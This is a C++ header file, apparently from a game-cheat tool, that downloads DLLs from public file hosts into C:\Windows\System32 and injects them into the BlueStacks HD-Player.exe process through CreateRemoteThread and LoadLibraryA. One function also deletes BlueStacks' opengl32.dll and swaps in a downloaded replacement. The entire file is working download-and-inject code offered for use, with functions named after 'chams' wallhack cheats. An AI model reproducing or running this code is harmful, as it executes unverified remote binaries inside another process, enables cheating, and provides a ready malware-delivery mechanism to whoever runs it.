#ifndef DLL_MANAGER_H
#define DLL_MANAGER_H

#include <windows.h>
#include <wininet.h>
#include <urlmon.h>
#include <string>
#include <vector>
#include <thread>
#include <mutex>
#include <fstream>
#include <tlhelp32.h>
#include <shlwapi.h>
#include <sstream>

#pragma comment(lib, "wininet.lib")
#pragma comment(lib, "urlmon.lib")
#pragma comment(lib, "shlwapi.lib")

// External memory logs (defined in your main file)
extern std::string MemoryLogs;
extern std::mutex  MemoryLogMutex;
extern std::string MemoryLogs1;
extern std::mutex  MemoryLogMutex1;

// Helper function to convert wstring to string
inline std::string WStringToString(const std::wstring& wstr) {
    if (wstr.empty()) return std::string();
    int size_needed = WideCharToMultiByte(CP_UTF8, 0, &wstr[0], (int)wstr.size(), NULL, 0, NULL, NULL);
    std::string strTo(size_needed, 0);
    WideCharToMultiByte(CP_UTF8, 0, &wstr[0], (int)wstr.size(), &strTo[0], size_needed, NULL, NULL);
    return strTo;
}

class DLLManager {
private:
    std::string lastError;

    void AddLog(const std::string& msg) {
        std::lock_guard<std::mutex> lock(MemoryLogMutex);
        MemoryLogs = msg;
    }

    void AddLog1(const std::string& msg) {
        std::lock_guard<std::mutex> lock(MemoryLogMutex1);
        MemoryLogs1 = msg;
    }

public:
    // Get process ID by name (wide string version)
    DWORD GetProcessId(const std::wstring& processName) {
        DWORD processId = 0;
        HANDLE snapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);

        if (snapshot != INVALID_HANDLE_VALUE) {
            PROCESSENTRY32W processEntry = { sizeof(PROCESSENTRY32W) };
            if (Process32FirstW(snapshot, &processEntry)) {
                do {
                    if (_wcsicmp(processEntry.szExeFile, processName.c_str()) == 0) {
                        processId = processEntry.th32ProcessID;
                        break;
                    }
                } while (Process32NextW(snapshot, &processEntry));
            }
            CloseHandle(snapshot);
        }
        return processId;
    }

    // Check if file exists (wide string version)
    bool FileExists(const std::wstring& filePath) {
        return PathFileExistsW(filePath.c_str());
    }

    // Download file from URL (URL is narrow, file path is wide)
    bool DownloadFile(const std::string& url, const std::wstring& filePath) {
        std::wstring wurl(url.begin(), url.end());
        HRESULT hr = URLDownloadToFileW(NULL, wurl.c_str(), filePath.c_str(), 0, NULL);
        return SUCCEEDED(hr);
    }

    // Inject DLL into process (wide string DLL path)
    bool InjectDLL(DWORD processId, const std::wstring& dllPath) {
        if (processId == 0) {
            lastError = "Invalid process ID";
            return false;
        }

        HANDLE hProcess = OpenProcess(PROCESS_ALL_ACCESS, FALSE, processId);
        if (hProcess == NULL) {
            char errorMsg[256];
            sprintf_s(errorMsg, "Failed to open process. Error: %d", GetLastError());
            lastError = errorMsg;
            return false;
        }

        // Convert wide string to narrow for LoadLibraryA
        std::string narrowPath = WStringToString(dllPath);

        LPVOID pDllPath = VirtualAllocEx(hProcess, NULL, narrowPath.length() + 1,
            MEM_COMMIT, PAGE_READWRITE);
        if (pDllPath == NULL) {
            char errorMsg[256];
            sprintf_s(errorMsg, "Failed to allocate memory. Error: %d", GetLastError());
            lastError = errorMsg;
            CloseHandle(hProcess);
            return false;
        }

        if (!WriteProcessMemory(hProcess, pDllPath, narrowPath.c_str(), narrowPath.length() + 1, NULL)) {
            char errorMsg[256];
            sprintf_s(errorMsg, "Failed to write memory. Error: %d", GetLastError());
            lastError = errorMsg;
            VirtualFreeEx(hProcess, pDllPath, 0, MEM_RELEASE);
            CloseHandle(hProcess);
            return false;
        }

        HANDLE hThread = CreateRemoteThread(hProcess, NULL, 0,
            (LPTHREAD_START_ROUTINE)LoadLibraryA,
            pDllPath, 0, NULL);
        if (hThread == NULL) {
            char errorMsg[256];
            sprintf_s(errorMsg, "Failed to create remote thread. Error: %d", GetLastError());
            lastError = errorMsg;
            VirtualFreeEx(hProcess, pDllPath, 0, MEM_RELEASE);
            CloseHandle(hProcess);
            return false;
        }

        WaitForSingleObject(hThread, INFINITE);

        VirtualFreeEx(hProcess, pDllPath, 0, MEM_RELEASE);
        CloseHandle(hThread);
        CloseHandle(hProcess);

        return true;
    }

    // Main function: download (if needed) and inject (wide string version)
    bool DownloadAndInject(const std::string& url, const std::wstring& dllPath,
        const std::wstring& processName, bool forceDownload = false) {
        // Check if DLL already exists
        if (!forceDownload && FileExists(dllPath)) {
            AddLog("DLL already exists: " + WStringToString(dllPath));
        }
        else {
            AddLog("Downloading DLL from: " + url);

            if (DownloadFile(url, dllPath)) {
                AddLog("Download successful: " + WStringToString(dllPath));
            }
            else {
                AddLog("Download FAILED: " + url);
                return false;
            }
        }

        // Find process
        DWORD pid = GetProcessId(processName);
        if (pid == 0) {
            AddLog("Process not found: " + WStringToString(processName));
            return false;
        }

        // Convert PID to string using sprintf_s
        char pidStr[32];
        sprintf_s(pidStr, " (PID: %lu)", pid);
        AddLog("Found process: " + WStringToString(processName) + pidStr);

        // Inject
        if (InjectDLL(pid, dllPath)) {
            AddLog("Injection successful!");
            return true;
        }
        else {
            AddLog("Injection failed: " + lastError);
            return false;
        }
    }

    std::string GetLastError() { return lastError; }
};

// ============== Your specific functions (refactored with wide strings) ==============

inline void ChamsTransparent() {
    DLLManager dll;
    std::string url = "https://firebasestorage.googleapis.com/v0/b/apps-store-7224f.appspot.com/o/Esp.dll?alt=media&token=6fb3e37e-0ae7-49fe-92c7-10706b256301";
    std::wstring dllPath = L"C:\\Windows\\System32\\Esp.dll";

    dll.DownloadAndInject(url, dllPath, L"HD-Player.exe");
}

inline void ChamsMenu() {
    DLLManager dll;
    std::string url = "https://files.catbox.moe/5ikx0w.dll";
    std::wstring dllPath = L"C:\\Windows\\System32\\5ikx0w.dll";

    dll.DownloadAndInject(url, dllPath, L"HD-Player.exe");
}

inline void FixChams() {
    DLLManager dll;
    std::string url = "https://files.catbox.moe/26sqne.dll";

    std::vector<std::wstring> paths;
    paths.push_back(L"C:\\Program Files\\BlueStacks_nxt\\opengl32.dll");
    paths.push_back(L"C:\\Program Files\\BlueStacks_msi5\\opengl32.dll");

    bool fixed = false;

    for (size_t i = 0; i < paths.size(); ++i) {
        const std::wstring& dllPath = paths[i];

        if (dll.FileExists(dllPath)) {
            // Use Windows API to delete file (C++14 compatible)
            DeleteFileW(dllPath.c_str());
        }

        if (dll.DownloadFile(url, dllPath)) {
            fixed = true;
        }
    }

    if (fixed) {
        std::lock_guard<std::mutex> lock(MemoryLogMutex);
        MemoryLogs = "Successfully replaced OpenGL (Chams fixed)";
    }
    else {
        std::lock_guard<std::mutex> lock(MemoryLogMutex);
        MemoryLogs = "Failed to replace OpenGL (Contact Devs)";
    }
}

inline void ChamsLine() {
    DLLManager dll;
    std::string url = "https://files.catbox.moe/xdgioy.text";
    std::wstring dllPath = L"C:\\Windows\\System32\\m1.dll";

    dll.DownloadAndInject(url, dllPath, L"HD-Player.exe");
}

inline void ChamsRed() {
    DLLManager dll;
    std::string url = "https://firebasestorage.googleapis.com/v0/b/apps-store-7224f.appspot.com/o/ChamsRed.dll?alt=media&token=f64898ee-a948-4b98-a520-e68b62401dc5";
    std::wstring dllPath = L"C:\\Windows\\System32\\ChamsRed.dll";

    dll.DownloadAndInject(url, dllPath, L"HD-Player.exe");
}

inline void ChamsBlueBOX() {
    DLLManager dll;
    std::string url = "https://file.garden/ad5MVdfoF0kAW8Pf/AxC_DLL.dll2.dll";
    std::wstring dllPath = L"C:\\Windows\\System32\\AxC_DLL.dll2.dll";

    dll.DownloadAndInject(url, dllPath, L"HD-Player.exe");
}

inline void ChamsWallFix() {
    DLLManager dll;
    std::string url = "https://firebasestorage.googleapis.com/v0/b/apps-store-7224f.appspot.com/o/HologramBlue.dll?alt=media&token=3e038e06-0f2e-416a-a011-760f68030a2e";
    std::wstring dllPath = L"C:\\Windows\\System32\\HologramBlue.dll";

    dll.DownloadAndInject(url, dllPath, L"HD-Player.exe");
}

inline void ChamsBox() {
    DLLManager dll;
    std::string url = "https://files.catbox.moe/7v7bc2.dll";
    std::wstring dllPath = L"C:\\Windows\\System32\\m5.dll";

    dll.DownloadAndInject(url, dllPath, L"HD-Player.exe");
}

inline void ChamsMoco() {
    DLLManager dll;
    std::string url = "https://files.catbox.moe/9h0fqp.dll";
    std::wstring dllPath = L"C:\\Windows\\System32\\m26.dll";

    dll.DownloadAndInject(url, dllPath, L"HD-Player.exe");
}

inline void ChamsRgb() {
    DLLManager dll;
    std::string url = "https://firebasestorage.googleapis.com/v0/b/apps-store-7224f.appspot.com/o/ChamsRed.dll?alt=media&token=f64898ee-a948-4b98-a520-e68b62401dc5";
    std::wstring dllPath = L"C:\\Windows\\System32\\ChamsRed.dll";

    dll.DownloadAndInject(url, dllPath, L"HD-Player.exe");
}

inline void Hologram() {
    DLLManager dll;
    std::string url = "https://firebasestorage.googleapis.com/v0/b/apps-store-7224f.appspot.com/o/boxwhite.dll?alt=media&token=cdb37f16-8e65-41d8-8405-92db337564f1";
    std::wstring dllPath = L"C:\\Windows\\System32\\boxwhite.dll";

    dll.DownloadAndInject(url, dllPath, L"HD-Player.exe");
}

#endif // DLL_MANAGER_H
